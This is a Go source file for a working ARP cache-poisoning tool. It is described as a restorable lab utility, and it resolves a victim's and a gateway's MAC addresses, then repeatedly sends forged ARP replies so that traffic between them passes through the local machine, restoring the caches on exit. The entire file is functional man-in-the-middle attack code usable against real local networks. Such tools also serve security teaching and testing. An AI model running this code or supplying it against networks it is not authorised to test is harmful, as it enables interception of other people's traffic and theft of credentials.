// Package arp implements explicitly scoped, restorable IPv4 ARP poisoning for
// a local layer-2 lab network.
package arp

import (
	"context"
	"errors"
	"fmt"
	"net"
	"time"

	"github.com/gopacket/gopacket"
	"github.com/gopacket/gopacket/layers"
	"github.com/gopacket/gopacket/pcap"
)

const (
	DefaultInterval        = 2 * time.Second
	DefaultRestoreAttempts = 5
	DefaultRestoreInterval = 200 * time.Millisecond
	resolveTimeout         = 4 * time.Second
	readTimeout            = 500 * time.Millisecond
)

type Logger interface {
	Printf(format string, args ...any)
}

type Config struct {
	Interface       string
	Victim          net.IP
	Gateway         net.IP
	Interval        time.Duration
	RestoreAttempts int
	RestoreInterval time.Duration
}

type PacketWriter interface {
	WritePacketData([]byte) error
}

func ValidateConfig(config Config) error {
	if config.Interval < 0 {
		return errors.New("poison interval cannot be negative")
	}
	if config.Interval == 0 {
		config.Interval = DefaultInterval
	}
	if config.Interval <= 0 {
		return errors.New("poison interval must be greater than zero")
	}
	if config.RestoreAttempts < 0 || config.RestoreInterval < 0 {
		return errors.New("restoration settings cannot be negative")
	}
	if !validTarget(config.Victim) || !validTarget(config.Gateway) {
		return errors.New("victim and gateway must be unicast IPv4 addresses")
	}
	if config.Victim.Equal(config.Gateway) {
		return errors.New("victim and gateway must be different addresses")
	}
	return nil
}

func validTarget(ip net.IP) bool {
	return ip != nil && ip.To4() != nil && !ip.IsUnspecified() && !ip.IsLoopback() && !ip.IsMulticast() && !ip.Equal(net.IPv4bcast)
}

// Run resolves both targets, poisons until cancellation, and always attempts
// restoration after the first poisoning transmission is attempted.
func Run(ctx context.Context, config Config, logger Logger) (returnErr error) {
	if logger == nil {
		logger = discardLogger{}
	}
	if config.Interval == 0 {
		config.Interval = DefaultInterval
	}
	if config.RestoreAttempts == 0 {
		config.RestoreAttempts = DefaultRestoreAttempts
	}
	if config.RestoreInterval == 0 {
		config.RestoreInterval = DefaultRestoreInterval
	}
	if err := ValidateConfig(config); err != nil {
		return err
	}

	iface, myIP, err := selectInterface(config.Interface, config.Victim, config.Gateway)
	if err != nil {
		return err
	}
	myMAC := iface.HardwareAddr
	handle, err := pcap.OpenLive(iface.Name, 65535, false, readTimeout)
	if err != nil {
		return fmt.Errorf("open ARP interface %s: %w", iface.Name, err)
	}
	defer handle.Close()
	if err := handle.SetBPFFilter("arp"); err != nil {
		return fmt.Errorf("set ARP capture filter: %w", err)
	}

	logger.Printf("[*] resolving victim %s ...", config.Victim)
	victimMAC, err := resolveMAC(handle, myMAC, myIP, config.Victim)
	if err != nil {
		return fmt.Errorf("resolve victim: %w", err)
	}
	logger.Printf("[*] resolving gateway %s ...", config.Gateway)
	gatewayMAC, err := resolveMAC(handle, myMAC, myIP, config.Gateway)
	if err != nil {
		return fmt.Errorf("resolve gateway: %w", err)
	}
	logger.Printf("[+] victim %s @ %s | gateway %s @ %s | local %s @ %s", config.Victim, victimMAC, config.Gateway, gatewayMAC, myIP, myMAC)
	logger.Printf("[!] IP forwarding must be enabled separately for victim traffic to continue")

	poison := func() error {
		if err := SendARP(handle, myMAC, victimMAC, config.Gateway, myMAC, config.Victim, victimMAC, layers.ARPReply); err != nil {
			return fmt.Errorf("poison victim: %w", err)
		}
		if err := SendARP(handle, myMAC, gatewayMAC, config.Victim, myMAC, config.Gateway, gatewayMAC, layers.ARPReply); err != nil {
			return fmt.Errorf("poison gateway: %w", err)
		}
		return nil
	}

	poisoningStarted := false
	defer func() {
		if !poisoningStarted {
			return
		}
		logger.Printf("[*] attempting ARP cache restoration ...")
		restoreErr := restore(handle, config, myMAC, victimMAC, gatewayMAC)
		if restoreErr != nil {
			logger.Printf("[!] restoration attempted with errors; verify both hosts' ARP caches: %v", restoreErr)
			returnErr = errors.Join(returnErr, fmt.Errorf("restore ARP caches: %w", restoreErr))
			return
		}
		logger.Printf("[+] restoration packets sent; cache updates are not independently verified")
	}()

	poisoningStarted = true
	if err := poison(); err != nil {
		return err
	}
	logger.Printf("[+] poisoning %s <-> %s every %s; Ctrl-C to stop and restore", config.Victim, config.Gateway, config.Interval)
	ticker := time.NewTicker(config.Interval)
	defer ticker.Stop()
	for {
		select {
		case <-ctx.Done():
			return nil
		case <-ticker.C:
			if err := poison(); err != nil {
				return err
			}
		}
	}
}

func restore(writer PacketWriter, config Config, myMAC, victimMAC, gatewayMAC net.HardwareAddr) error {
	var errs []error
	for attempt := 1; attempt <= config.RestoreAttempts; attempt++ {
		if err := SendARP(writer, myMAC, victimMAC, config.Gateway, gatewayMAC, config.Victim, victimMAC, layers.ARPReply); err != nil {
			errs = append(errs, fmt.Errorf("restore victim attempt %d: %w", attempt, err))
		}
		if err := SendARP(writer, myMAC, gatewayMAC, config.Victim, victimMAC, config.Gateway, gatewayMAC, layers.ARPReply); err != nil {
			errs = append(errs, fmt.Errorf("restore gateway attempt %d: %w", attempt, err))
		}
		if attempt < config.RestoreAttempts {
			time.Sleep(config.RestoreInterval)
		}
	}
	return errors.Join(errs...)
}

func selectInterface(name string, victim, gateway net.IP) (*net.Interface, net.IP, error) {
	if name != "" {
		iface, err := net.InterfaceByName(name)
		if err != nil {
			return nil, nil, fmt.Errorf("interface %s: %w", name, err)
		}
		ip, err := validateInterface(iface, victim, gateway)
		return iface, ip, err
	}
	interfaces, err := net.Interfaces()
	if err != nil {
		return nil, nil, fmt.Errorf("list interfaces: %w", err)
	}
	var lastErr error
	for i := range interfaces {
		ip, err := validateInterface(&interfaces[i], victim, gateway)
		if err == nil {
			return &interfaces[i], ip, nil
		}
		lastErr = err
	}
	if lastErr != nil {
		return nil, nil, fmt.Errorf("no interface reaches both targets on one IPv4 subnet: %w", lastErr)
	}
	return nil, nil, errors.New("no interface reaches both targets")
}

func validateInterface(iface *net.Interface, victim, gateway net.IP) (net.IP, error) {
	if iface.Name == "any" || iface.Flags&net.FlagLoopback != 0 {
		return nil, errors.New("ARP requires a physical Ethernet interface, not any/loopback")
	}
	if iface.Flags&net.FlagUp == 0 {
		return nil, fmt.Errorf("interface %s is down", iface.Name)
	}
	if len(iface.HardwareAddr) != 6 {
		return nil, fmt.Errorf("interface %s has no 6-byte Ethernet address", iface.Name)
	}
	addresses, err := iface.Addrs()
	if err != nil {
		return nil, fmt.Errorf("list addresses for %s: %w", iface.Name, err)
	}
	return addressForTargets(iface.Name, addresses, victim, gateway)
}

func addressForTargets(ifaceName string, addresses []net.Addr, victim, gateway net.IP) (net.IP, error) {
	for _, address := range addresses {
		network, ok := address.(*net.IPNet)
		if !ok || network.IP.To4() == nil {
			continue
		}
		local := network.IP.To4()
		if !validTarget(local) || local.Equal(victim) || local.Equal(gateway) {
			continue
		}
		if network.Contains(victim) && network.Contains(gateway) {
			return local, nil
		}
	}
	return nil, fmt.Errorf("interface %s has no IPv4 subnet containing local host, victim %s, and gateway %s", ifaceName, victim, gateway)
}

// SendARP serializes and transmits one ARP frame, returning all validation,
// serialization, and transmission failures.
func SendARP(writer PacketWriter, ethSrc, ethDst net.HardwareAddr, senderIP net.IP, senderMAC net.HardwareAddr, targetIP net.IP, targetMAC net.HardwareAddr, operation uint16) error {
	if writer == nil {
		return errors.New("nil ARP packet writer")
	}
	if len(ethSrc) != 6 || len(ethDst) != 6 || len(senderMAC) != 6 || len(targetMAC) != 6 {
		return errors.New("ARP Ethernet addresses must be 6 bytes")
	}
	if senderIP.To4() == nil || targetIP.To4() == nil {
		return errors.New("ARP protocol addresses must be IPv4")
	}
	if operation != layers.ARPRequest && operation != layers.ARPReply {
		return fmt.Errorf("unsupported ARP operation %d", operation)
	}
	ethernet := &layers.Ethernet{EthernetType: layers.EthernetTypeARP, SrcMAC: ethSrc, DstMAC: ethDst}
	arp := &layers.ARP{
		AddrType: layers.LinkTypeEthernet, Protocol: layers.EthernetTypeIPv4,
		HwAddressSize: 6, ProtAddressSize: 4, Operation: operation,
		SourceHwAddress: senderMAC, SourceProtAddress: senderIP.To4(),
		DstHwAddress: targetMAC, DstProtAddress: targetIP.To4(),
	}
	buffer := gopacket.NewSerializeBuffer()
	if err := gopacket.SerializeLayers(buffer, gopacket.SerializeOptions{FixLengths: true}, ethernet, arp); err != nil {
		return fmt.Errorf("serialize ARP packet: %w", err)
	}
	if err := writer.WritePacketData(buffer.Bytes()); err != nil {
		return fmt.Errorf("transmit ARP packet: %w", err)
	}
	return nil
}

type arpHandle interface {
	PacketWriter
	ReadPacketData() ([]byte, gopacket.CaptureInfo, error)
}

func resolveMAC(handle arpHandle, myMAC net.HardwareAddr, myIP, target net.IP) (net.HardwareAddr, error) {
	broadcast := net.HardwareAddr{0xff, 0xff, 0xff, 0xff, 0xff, 0xff}
	zero := net.HardwareAddr{0, 0, 0, 0, 0, 0}
	deadline := time.Now().Add(resolveTimeout)
	for time.Now().Before(deadline) {
		if err := SendARP(handle, myMAC, broadcast, myIP, myMAC, target, zero, layers.ARPRequest); err != nil {
			return nil, err
		}
		data, _, err := handle.ReadPacketData()
		if errors.Is(err, pcap.NextErrorTimeoutExpired) {
			continue
		}
		if err != nil {
			return nil, fmt.Errorf("read ARP reply: %w", err)
		}
		packet := gopacket.NewPacket(data, layers.LayerTypeEthernet, gopacket.DecodeOptions{Lazy: true, NoCopy: true})
		layer := packet.Layer(layers.LayerTypeARP)
		if layer == nil {
			continue
		}
		reply, ok := layer.(*layers.ARP)
		if !ok || reply.Operation != layers.ARPReply || !net.IP(reply.SourceProtAddress).Equal(target) || !net.IP(reply.DstProtAddress).Equal(myIP) {
			continue
		}
		mac := net.HardwareAddr(reply.SourceHwAddress)
		if len(mac) == 6 {
			return append(net.HardwareAddr(nil), mac...), nil
		}
	}
	return nil, fmt.Errorf("no ARP reply from %s within %s", target, resolveTimeout)
}

type discardLogger struct{}

func (discardLogger) Printf(string, ...any) {}
